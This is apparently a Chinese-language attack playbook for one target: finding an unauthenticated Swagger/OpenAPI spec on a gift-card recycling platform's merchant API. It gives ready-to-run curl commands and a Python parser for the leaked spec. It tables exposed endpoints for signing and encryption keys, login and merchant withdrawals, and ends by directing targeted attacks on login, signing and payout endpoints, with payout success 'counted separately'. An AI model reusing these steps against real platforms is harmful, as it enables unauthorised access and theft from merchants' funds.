# 礼品卡回收平台商户端 API：Swagger/OpenAPI 文档未鉴权全量暴露

## 一、前置条件
- 目标为「礼品卡 / 卡券回收」类平台的**商户端 API 主机**，通常与官网/PC 前端分域（形如 `mapi.<主域>`），后端为 ASP.NET Core + Swashbuckle。
- 网络：目标域名若走 mihomo/tun **fake-ip**（`dig` 得到 198.18.x.x），**必须走代理**（本环境 `http://127.0.0.1:7891`），此时不要加 `--noproxy '*'`，否则连到 fake-ip 拿不到真响应。能直连源站真 IP 时才用 `--noproxy '*'`。
- 无需任何账号 / Cookie / Token。

## 二、请求 / 命令

```bash
PROXY=http://127.0.0.1:7891 # fake-ip 环境；直连真机时改用 --noproxy '*'
BASE=https://mapi.target170.example.com

# 1) 判 Swagger UI 匿名可达
curl -s -x $PROXY "$BASE/swagger/index.html" | grep -o '<title>[^<]*</title>'

# 2) 下完整 OpenAPI 规范（关键判据：200 + 字节数 + 可解析 JSON）
curl -s -x $PROXY -o sw.json -w "[%{http_code} %{size_download}]\n" \
 "$BASE/swagger/v1/swagger.json"

# 3) 统计 paths / operations 并按 controller 分组
python3 - <<'PY'
import json
d=json.load(open('sw.json'))
ps=d.get('paths',{})
print('paths=',len(ps),'operations=',sum(len(v) for v in ps.values))
from collections import defaultdict
g=defaultdict(list)
for p,ms in ps.items:
 parts=p.strip('/').split('/')
 ctrl=parts[1] if len(parts)>1 else '?'
 for m in ms: g[ctrl].append(f"{m.upper} {p}")
for c,v in g.items:
 print(f"\n== {c} ({len(v)}) ==")
 for x in v: print(' ',x)
PY

# 4) 负控：业务接口应 401（证明「文档公有、接口受控」）
curl -s -o /dev/null -w "CardClassOptions -> %{http_code}\n" \
 -x $PROXY "$BASE/api/MerchantFront/CardClassOptions"
curl -s -o /dev/null -w "CardProductOptions -> %{http_code}\n" \
 -x $PROXY "$BASE/api/MerchantFront/CardProductOptions?cardProductType=1"
```

## 三、判据
- 命中：`/swagger/index.html` 200 且返回 `<title>Swagger UI</title>`；`swagger.json` 200 且 `json.load` 成功、`paths` 数量可观（本例 69 path / 71 operation，184,564 字节）。
- 控制器组为 `MerchantFront` / `MerchantFrontSupply` / `MerchantWithdrawal` 之类商户/资金域命名 → 高价值。
- 负控 401（或 403）落在业务接口上 → 说明文档暴露是独立缺陷，不是接口本身无鉴权。

## 四、泄露出来的高价值接口契约（后续定向测试直接照抄参数结构）
| 方法 | 路径 | 价值 |
|-|-|-|
| POST | /Api/MerchantFront/Login | 商户登录入参（账号/密码/验证码字段名） |
| GET / PUT | /Api/MerchantFront/SignStr | **签名密钥** 读取 / 写入（请求签名算法与密钥字段） |
| GET | /Api/MerchantFront/EncodeStr | **数据加密密钥** 读取 |
| POST | /Api/MerchantWithdrawal/MerchantWithdrawal | **商户提现/代付** 申请（收款账户、金额、通道字段） |
| POST | /Api/MerchantFrontSupply/SubmitCard | 卡号兑换凭证提交（提交/重提交/商户改价） |
| — | 结算账号增删改、财务记录导出、销卡订单导出、交易密码重置、子账号管理 | 资金链路上下游 |

## 五、失败时常见原因
- 一律超时 / 连接被拒而 `dig` 为 198.18.x：没走代理（fake-ip 环境必须 `-x $PROXY`）。
- 直连真机时返回的是 SPA 外壳 200 HTML：没加 `--noproxy '*'` 被本机代理改写，或 Host 不对（同 IP 多 web root，需 `--resolve` 钉域名）。
- `/swagger/index.html` 200 但 `/swagger/v1/swagger.json` 404：Swashbuckle 改了 RoutePrefix（试 `/swagger/v1/swagger.json`、`/swagger/{doc}/swagger.json`、`/index.json`），或只对外开放 UI 未暴露 json。
- json 200 但内容为空 / paths=0：被全局鉴权中间件拦成 401 包在 200 壳里，判为非命中。
- 命中后**不要**把文档暴露等同为可利用：业务接口仍需凭证（本例 CardClassOptions 401），下一步是拿 swagger 的入参结构去做登录/签名/提现接口的定向验证与凭证补齐，出款成功与否另计。
